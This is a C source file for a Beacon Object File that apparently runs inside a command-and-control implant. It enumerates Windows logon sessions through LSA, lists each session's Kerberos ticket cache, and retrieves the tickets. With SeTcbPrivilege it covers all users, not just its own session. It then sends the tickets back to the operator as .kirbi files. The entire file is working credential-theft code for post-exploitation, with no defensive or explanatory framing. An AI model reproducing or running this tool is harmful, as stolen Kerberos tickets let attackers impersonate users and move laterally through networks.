#include <windows.h>
#include "bofdefs.h"
#include "adaptix.h"

#include "phantom_types.h"
#include "phantom_imports.h"
#include "phantom_base.c"
#include "phantom_lsa.c"
#include "phantom_kerb.c"

static void Ph_PrintSessionHeader(const LUID* luid, const SECURITY_LOGON_SESSION_DATA* d)
{
    char* user = (d->UserName.Length)
                 ? Ph_WToUtf8(d->UserName.Buffer, d->UserName.Length / (int)sizeof(wchar_t)) : NULL;
    char* dom  = (d->LogonDomain.Length)
                 ? Ph_WToUtf8(d->LogonDomain.Buffer, d->LogonDomain.Length / (int)sizeof(wchar_t)) : NULL;
    char* pkg  = (d->AuthenticationPackage.Length)
                 ? Ph_WToUtf8(d->AuthenticationPackage.Buffer,
                              d->AuthenticationPackage.Length / (int)sizeof(wchar_t)) : NULL;

    BeaconPrintf(CALLBACK_OUTPUT,
        "\n[+] session %08lx:%08lx  %s\\%s  ap=%s  logon_type=%lu",
        (ULONG)luid->HighPart, (ULONG)luid->LowPart,
        dom  ? dom  : "?",
        user ? user : "?",
        pkg  ? pkg  : "?",
        (ULONG)d->LogonType);

    if (user) intFree(user);
    if (dom)  intFree(dom);
    if (pkg)  intFree(pkg);
}

static void Ph_PrintCacheEntry(ULONG idx, const PH_CACHE_ENTRY* t)
{
    char* cn = (t->ClientName.Length)
               ? Ph_WToUtf8(t->ClientName.Buffer, t->ClientName.Length / (int)sizeof(wchar_t)) : NULL;
    char* cr = (t->ClientRealm.Length)
               ? Ph_WToUtf8(t->ClientRealm.Buffer, t->ClientRealm.Length / (int)sizeof(wchar_t)) : NULL;
    char* sn = (t->ServerName.Length)
               ? Ph_WToUtf8(t->ServerName.Buffer, t->ServerName.Length / (int)sizeof(wchar_t)) : NULL;

    char tStart[32], tEnd[32], tRen[32];
    Ph_FormatFileTime(t->StartTime, tStart, sizeof(tStart));
    Ph_FormatFileTime(t->EndTime,   tEnd,   sizeof(tEnd));
    Ph_FormatFileTime(t->RenewTime, tRen,   sizeof(tRen));

    BeaconPrintf(CALLBACK_OUTPUT,
        "    [%lu] %s@%s  ->  %s"
        "\n        etype  : %s"
        "\n        flags  : 0x%08lx"
        "\n        start  : %s"
        "\n        end    : %s"
        "\n        renew  : %s",
        idx,
        cn ? cn : "?",
        cr ? cr : "?",
        sn ? sn : "?",
        Ph_EtypeName(t->EncryptionType),
        t->TicketFlags,
        tStart, tEnd, tRen);

    if (cn) intFree(cn);
    if (cr) intFree(cr);
    if (sn) intFree(sn);
}

static BOOL Ph_DownloadKirbi(const PH_CACHE_ENTRY* t, const PH_EXTERNAL_TICKET* ext)
{
    if (!ext->EncodedTicket || !ext->EncodedTicketSize) return FALSE;

    char name[320];
    intZeroMemory(name, sizeof(name));
    Ph_BuildKirbiName(&t->ClientName, &t->ServerName, t->EndTime, name, (int)sizeof(name));

    AxDownloadMemory(name, (char*)ext->EncodedTicket, (int)ext->EncodedTicketSize);
    return TRUE;
}

static void Ph_WalkSession(HANDLE hLsa, ULONG pkgId, const LUID* luid,
                           BOOL listOnly, ULONG* pSeen, ULONG* pDumped)
{
    PPH_CACHE_RESP resp = NULL;
    ULONG          respLen = 0;

    NTSTATUS st = Ph_QueryCache(hLsa, pkgId, luid, &resp, &respLen);
    if (!NT_SUCCESS(st)) {
        BeaconPrintf(CALLBACK_OUTPUT, "    (no kerberos cache: 0x%08lx)", (ULONG)st);
        return;
    }
    if (!resp || resp->CountOfTickets == 0) {
        BeaconPrintf(CALLBACK_OUTPUT, "    (0 tickets)");
        if (resp) SECUR32$LsaFreeReturnBuffer(resp);
        return;
    }

    BeaconPrintf(CALLBACK_OUTPUT, "    tickets: %lu", resp->CountOfTickets);

    for (ULONG i = 0; i < resp->CountOfTickets; i++) {
        PH_CACHE_ENTRY* t = &resp->Tickets[i];
        Ph_PrintCacheEntry(i, t);
        (*pSeen)++;

        if (listOnly) continue;

        PPH_RETRIEVE_RESP rr = NULL;
        ULONG             rrLen = 0;
        NTSTATUS rs = Ph_RetrieveKirbi(hLsa, pkgId, luid, &t->ServerName, &rr, &rrLen);
        if (!NT_SUCCESS(rs) || !rr) {
            BeaconPrintf(CALLBACK_OUTPUT, "        [!] retrieve failed: 0x%08lx", (ULONG)rs);
            if (rr) SECUR32$LsaFreeReturnBuffer(rr);
            continue;
        }

        if (Ph_DownloadKirbi(t, &rr->Ticket)) {
            BeaconPrintf(CALLBACK_OUTPUT,
                "        [+] kirbi downloaded (%lu bytes)",
                rr->Ticket.EncodedTicketSize);
            (*pDumped)++;
        }
        SECUR32$LsaFreeReturnBuffer(rr);
    }

    SECUR32$LsaFreeReturnBuffer(resp);
}

void go(char* args, int argslen)
{
    datap parser;
    intZeroMemory(&parser, sizeof(parser));
    BeaconDataParse(&parser, args, argslen);
    int listOnly = BeaconDataInt(&parser);
    int wantAll  = BeaconDataInt(&parser);

    HANDLE   hLsa    = NULL;
    BOOL     trusted = FALSE;
    NTSTATUS st      = Ph_ConnectLsa(&hLsa, &trusted);
    if (!NT_SUCCESS(st) || !hLsa) {
        BeaconPrintf(CALLBACK_ERROR, "[!] LSA connect failed: 0x%08lx", (ULONG)st);
        return;
    }

    ULONG pkgId = 0;
    st = Ph_LookupKerberos(hLsa, &pkgId);
    if (!NT_SUCCESS(st)) {
        BeaconPrintf(CALLBACK_ERROR, "[!] kerberos package not found: 0x%08lx", (ULONG)st);
        Ph_DisconnectLsa(hLsa);
        return;
    }

    BeaconPrintf(CALLBACK_OUTPUT,
        "[*] mode=%s  channel=%s  kerb_pkg=%lu",
        listOnly ? "list" : "dump",
        trusted  ? "trusted (SeTcbPrivilege)" : "untrusted (own session only)",
        pkgId);

    LUID selfLuid;
    intZeroMemory(&selfLuid, sizeof(selfLuid));
    BOOL haveSelf = Ph_CurrentLuid(&selfLuid);

    PLUID luids     = NULL;
    ULONG luidCount = 0;
    st = SECUR32$LsaEnumerateLogonSessions(&luidCount, &luids);
    if (!NT_SUCCESS(st) || !luids) {
        BeaconPrintf(CALLBACK_ERROR, "[!] LsaEnumerateLogonSessions: 0x%08lx", (ULONG)st);
        Ph_DisconnectLsa(hLsa);
        return;
    }
    BeaconPrintf(CALLBACK_OUTPUT, "[*] logon sessions discovered: %lu", luidCount);

    ULONG seen = 0, dumped = 0, visited = 0;

    for (ULONG i = 0; i < luidCount; i++) {
        BOOL isSelf = haveSelf
                      && luids[i].LowPart  == selfLuid.LowPart
                      && luids[i].HighPart == selfLuid.HighPart;

        if (!wantAll && !isSelf) continue;
        if (!trusted && !isSelf) continue;

        PSECURITY_LOGON_SESSION_DATA data = NULL;
        NTSTATUS gs = SECUR32$LsaGetLogonSessionData(&luids[i], &data);
        if (!NT_SUCCESS(gs) || !data) {
            if (data) SECUR32$LsaFreeReturnBuffer(data);
            continue;
        }
        if (data->LogonType == 0) {
            SECUR32$LsaFreeReturnBuffer(data);
            continue;
        }

        visited++;
        Ph_PrintSessionHeader(&luids[i], data);
        Ph_WalkSession(hLsa, pkgId, &luids[i], listOnly, &seen, &dumped);
        SECUR32$LsaFreeReturnBuffer(data);
    }

    BeaconPrintf(CALLBACK_OUTPUT,
        "\n[*] done.  sessions_visited=%lu  tickets_seen=%lu  kirbi_downloaded=%lu",
        visited, seen, dumped);

    SECUR32$LsaFreeReturnBuffer(luids);
    Ph_DisconnectLsa(hLsa);
}
